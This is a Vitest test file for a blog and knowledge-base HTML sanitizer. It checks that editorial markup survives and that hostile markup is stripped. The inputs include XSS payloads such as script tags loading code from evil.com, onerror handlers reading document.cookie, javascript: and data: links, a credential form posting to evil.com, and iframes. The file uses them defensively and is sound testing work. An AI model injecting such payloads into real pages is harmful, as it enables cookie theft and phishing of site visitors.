import { describe, it, expect } from "vitest";
import { sanitizeBlogContent } from "../sanitize";
import { sanitizeArticleHtml } from "@/lib/kb/sanitize";

describe("Blog & Knowledge Base Content Sanitization", () => {
    describe("sanitizeBlogContent & sanitizeArticleHtml tag allowlist", () => {
        it("preserves valid TipTap editorial markup", () => {
            const cleanHtml = `
                <h1>API Design Principles</h1>
                <h2>REST Semantics</h2>
                <p>Building <strong>resilient</strong>, <em>scalable</em>, and <u>maintainable</u> APIs.</p>
                <p>Strike this <strike>outdated</strike> or <s>deprecated</s> pattern and <mark>highlight</mark> this.</p>
                <ul>
                    <li>Idempotency</li>
                    <li>Pagination</li>
                </ul>
                <ol>
                    <li>Step one</li>
                    <li>Step two</li>
                </ol>
                <blockquote>Architecture is about trade-offs.</blockquote>
                <pre><code class="language-typescript">const apiKey = "secure";</code></pre>
                <hr />
                <p><a href="https://example.com/docs" target="_blank" rel="noopener noreferrer">Documentation</a></p>
                <img src="https://images.unsplash.com/photo-1" alt="API Diagram" title="Architecture" />
            `;

            const sanitized = sanitizeBlogContent(cleanHtml);

            expect(sanitized).toContain("<h1>API Design Principles</h1>");
            expect(sanitized).toContain("<h2>REST Semantics</h2>");
            expect(sanitized).toContain("<strong>resilient</strong>");
            expect(sanitized).toContain("<em>scalable</em>");
            expect(sanitized).toContain("<u>maintainable</u>");
            expect(sanitized).toContain("<li>Idempotency</li>");
            expect(sanitized).toContain("<blockquote>Architecture is about trade-offs.</blockquote>");
            expect(sanitized).toContain("<code class=\"language-typescript\">const apiKey = \"secure\";</code>");
            expect(sanitized).toContain("href=\"https://example.com/docs\"");
            expect(sanitized).toContain("alt=\"API Diagram\"");
        });

        it("preserves allowed attributes such as class, style, data-type", () => {
            const htmlWithAttrs = `<p style="text-align: center" class="lead-paragraph" data-type="callout">Centered text</p>`;
            const sanitized = sanitizeBlogContent(htmlWithAttrs);

            expect(sanitized).toMatch(/text-align:\s*center/);
            expect(sanitized).toContain("class=\"lead-paragraph\"");
            expect(sanitized).toContain("data-type=\"callout\"");
        });

        it("preserves TipTap task list data attributes without allowing form inputs", () => {
            const taskListHtml = `
                <ul data-type="taskList">
                    <li data-type="taskItem" data-checked="true">Completed task</li>
                    <li data-type="taskItem" data-checked="false">Pending task</li>
                </ul>
            `;
            const sanitized = sanitizeBlogContent(taskListHtml);

            expect(sanitized).toContain('data-type="taskList"');
            expect(sanitized).toContain('data-type="taskItem"');
            expect(sanitized).toContain('data-checked="true"');
            expect(sanitized).toContain('data-checked="false"');
            expect(sanitized).toContain("Completed task");
            expect(sanitized).toContain("Pending task");
        });

        it("preserves semantic table markup and safe table attributes while stripping XSS vectors", () => {
            const tableHtml = `
                <table class="security-table" onclick="alert(1)">
                    <thead>
                        <tr>
                            <th scope="col">Priority</th>
                            <th scope="col" colspan="2">Control &amp; Verification</th>
                        </tr>
                    </thead>
                    <tbody>
                        <tr>
                            <td rowspan="1" style="text-align: center; position: fixed"><strong>P0</strong></td>
                            <td>Tenant isolation<script>alert("xss")</script></td>
                            <td onmouseover="steal()">Cross-tenant tests<input type="checkbox" /></td>
                        </tr>
                    </tbody>
                    <tfoot>
                        <tr>
                            <td colspan="3">Review before every production launch.</td>
                        </tr>
                    </tfoot>
                </table>
            `;

            const sanitized = sanitizeBlogContent(tableHtml);

            expect(sanitized).toContain('<table class="security-table">');
            expect(sanitized).toContain("<thead>");
            expect(sanitized).toContain("<tbody>");
            expect(sanitized).toContain("<tfoot>");
            expect(sanitized).toContain('<th scope="col">Priority</th>');
            expect(sanitized).toContain('<th scope="col" colspan="2">Control &amp; Verification</th>');
            expect(sanitized).toContain('<td rowspan="1"');
            expect(sanitized).toMatch(/text-align:\s*center/);
            expect(sanitized).toContain('<td colspan="3">Review before every production launch.</td>');
            expect(sanitized).toContain("<strong>P0</strong>");
            expect(sanitized).not.toContain("onclick");
            expect(sanitized).not.toContain("onmouseover");
            expect(sanitized).not.toContain("position");
            expect(sanitized).not.toContain("<script");
            expect(sanitized).not.toContain("alert(");
            expect(sanitized).not.toContain("<input");
        });
    });

    describe("CSS & Style Attribute Sanitization", () => {
        it("allows legitimate formatting styles (text-align, color, background-color)", () => {
            const styledHtml = `
                <p style="text-align: right">Right aligned</p>
                <span style="color: #009FA8">Teal text</span>
                <mark style="background-color: rgb(255, 230, 0)">Highlighted</mark>
            `;
            const sanitized = sanitizeBlogContent(styledHtml);

            expect(sanitized).toMatch(/text-align:\s*right/);
            expect(sanitized).toMatch(/color:\s*#009FA8/i);
            expect(sanitized).toMatch(/background-color:\s*rgb\(255,\s*230,\s*0\)/i);
        });

        it("strips dangerous and interactive CSS rules (position, z-index, expression, behavior)", () => {
            const dangerousCss = `
                <p style="position: fixed; top: 0; left: 0; z-index: 99999; text-align: center">Clickjacking overlay</p>
                <div style="background-image: url('javascript:alert(1)')">Bad background</div>
                <span style="behavior: url(xss.htc)">HTC exploit</span>
            `;
            const sanitized = sanitizeBlogContent(dangerousCss);

            expect(sanitized).not.toContain("position");
            expect(sanitized).not.toContain("fixed");
            expect(sanitized).not.toContain("z-index");
            expect(sanitized).not.toContain("background-image");
            expect(sanitized).not.toContain("behavior");
            // Legitimate text-align is preserved while hazardous properties are dropped
            expect(sanitized).toMatch(/text-align:\s*center/);
        });
    });

    describe("Form & Interactive Element Disallowance", () => {
        it("strictly strips <input> elements and prevents form injection", () => {
            const inputHtml = `
                <div>
                    <input type="checkbox" checked />
                    <input type="text" name="password" value="secret" />
                    <input type="submit" value="Phish" />
                    <button onclick="steal()">Click me</button>
                    <form action="https://evil.com/login"><textarea>credential</textarea></form>
                </div>
            `;
            const sanitized = sanitizeBlogContent(inputHtml);

            expect(sanitized).not.toContain("<input");
            expect(sanitized).not.toContain("<button");
            expect(sanitized).not.toContain("<form");
            expect(sanitized).not.toContain("<textarea");
            expect(sanitized).not.toContain("evil.com");
        });
    });

    describe("XSS Prevention & Malicious Markup Stripping", () => {
        it("strips active script tags and executable content", () => {
            const malicious = `<p>Safe text</p><script>alert("XSS attack!")</script><script src="https://evil.com/payload.js"></script>`;
            const sanitized = sanitizeBlogContent(malicious);

            expect(sanitized).not.toContain("<script");
            expect(sanitized).not.toContain("alert(");
            expect(sanitized).not.toContain("evil.com");
            expect(sanitized).toContain("<p>Safe text</p>");
        });

        it("strips event handler attributes (onerror, onload, onclick, onmouseover)", () => {
            const malicious = `
                <img src="invalid-img.png" onerror="alert(document.cookie)" />
                <a href="https://example.com" onclick="stealData()">Link</a>
                <p onmouseover="eval('exploit')">Hover me</p>
                <body onload="initMalware()">
            `;

            const sanitized = sanitizeBlogContent(malicious);

            expect(sanitized).not.toContain("onerror");
            expect(sanitized).not.toContain("alert");
            expect(sanitized).not.toContain("onclick");
            expect(sanitized).not.toContain("stealData");
            expect(sanitized).not.toContain("onmouseover");
            expect(sanitized).not.toContain("onload");
            expect(sanitized).not.toContain("initMalware");
        });

        it("neutralizes javascript:, data:, and protocol-relative schemes in links", () => {
            const malicious = `
                <a href="javascript:alert(1)">Click for free gift</a>
                <a href="data:text/html,<script>alert(1)</script>">Data payload</a>
                <a href="//evil.com/phish">Protocol relative link</a>
                <a href="/safe/local/route">Valid relative link</a>
                <a href="#table-of-contents">Valid anchor</a>
            `;
            const sanitized = sanitizeBlogContent(malicious);

            expect(sanitized).not.toContain("javascript:");
            expect(sanitized).not.toContain("data:");
            expect(sanitized).not.toContain("//evil.com");
            expect(sanitized).toContain('href="/safe/local/route"');
            expect(sanitized).toContain('href="#table-of-contents"');
        });

        it("enforces rel='noopener noreferrer' on external links with target='_blank'", () => {
            const raw = '<a href="https://external.com/docs" target="_blank">External Docs</a>';
            const sanitized = sanitizeArticleHtml(raw);
            expect(sanitized).toContain('target="_blank"');
            expect(sanitized).toContain('rel="noopener noreferrer"');
        });

        it("preserves existing rel attributes while appending required noopener noreferrer for target='_blank'", () => {
            const raw = '<a href="https://external.com/sponsor" target="_blank" rel="sponsored nofollow">Sponsor</a>';
            const sanitized = sanitizeArticleHtml(raw);
            expect(sanitized).toContain('rel="sponsored nofollow noopener noreferrer"');
        });

        it("does not force rel='noopener noreferrer' on regular relative or non-blank links", () => {
            const raw = '<a href="/kb/architecture">Internal Link</a>';
            const sanitized = sanitizeArticleHtml(raw);
            expect(sanitized).not.toContain("rel=");
        });

        it("blocks dangerous embedded elements (iframe, embed, object)", () => {
            const malicious = `
                <iframe src="https://evil.com/phishing"></iframe>
                <object data="malware.swf"></object>
                <embed src="exploit.pdf"></embed>
            `;

            const sanitized = sanitizeBlogContent(malicious);

            expect(sanitized).not.toContain("<iframe");
            expect(sanitized).not.toContain("<object");
            expect(sanitized).not.toContain("<embed");
        });

        it("strips SVG and MathML vectors", () => {
            const vectorPayload = `
                <svg onload="alert('svg xss')"><circle r="10" /></svg>
                <math><mi xlink:href="javascript:alert(1)">X</mi></math>
            `;
            const sanitized = sanitizeBlogContent(vectorPayload);

            expect(sanitized).not.toContain("<svg");
            expect(sanitized).not.toContain("<math");
            expect(sanitized).not.toContain("<circle");
            expect(sanitized).not.toContain("alert('svg xss')");
        });
    });

    describe("Input Edge Cases & Defensiveness", () => {
        it("returns an empty string when input is null, undefined, or non-string", () => {
            expect(sanitizeBlogContent("")).toBe("");
            expect(sanitizeBlogContent(null as any)).toBe("");
            expect(sanitizeBlogContent(undefined as any)).toBe("");
            expect(sanitizeBlogContent(12345 as any)).toBe("");
            expect(sanitizeArticleHtml("")).toBe("");
            expect(sanitizeArticleHtml(null as any)).toBe("");
            expect(sanitizeArticleHtml(undefined as any)).toBe("");
        });

        it("handles malformed unclosed HTML tags gracefully without throwing", () => {
            const malformed = "<p>Unclosed paragraph <strong>Bold text without closing";
            expect(() => sanitizeBlogContent(malformed)).not.toThrow();
            const sanitized = sanitizeBlogContent(malformed);
            expect(sanitized).toContain("Unclosed paragraph");
        });

        it("sanitizes complete published article content without loss of structure", () => {
            const sampleArticleContent = `
                <h1>API Design Principles for Modern Web Applications: REST Semantics, Error Handling, and Idempotency</h1>
                <p>In modern software engineering, an Application Programming Interface (API) is more than an internal communication pipe.</p>
                <h2>1. Resource Modeling and URL Structure</h2>
                <p>Clean URL design is hierarchical, predictable, and self-documenting.</p>
                <ul>
                    <li><strong>Use Plural Nouns</strong>: <code>GET /v1/projects</code></li>
                    <li><strong>Limit Nested Relationships</strong></li>
                </ul>
                <pre><code class="language-typescript">export async function handleRequest(req: Request) {
    const id = req.headers.get("x-idempotency-key");
    return { ok: true };
}</code></pre>
                <p>Refer to RFC specifications: <a target="_blank" rel="noopener noreferrer" class="text-primary underline" href="https://www.rfc-editor.org/rfc/rfc9457.html">RFC 9457</a>.</p>
            `;

            const sanitized = sanitizeArticleHtml(sampleArticleContent);

            expect(sanitized).toContain("<h1>API Design Principles");
            expect(sanitized).toContain("<h2>1. Resource Modeling");
            expect(sanitized).toContain("<ul>");
            expect(sanitized).toContain("<li><strong>Use Plural Nouns</strong>");
            expect(sanitized).toContain("<code class=\"language-typescript\">");
            expect(sanitized).toContain("href=\"https://www.rfc-editor.org/rfc/rfc9457.html\"");
            expect(sanitized).toContain("target=\"_blank\"");
            expect(sanitized).toContain("rel=\"noopener noreferrer\"");
        });
    });
});
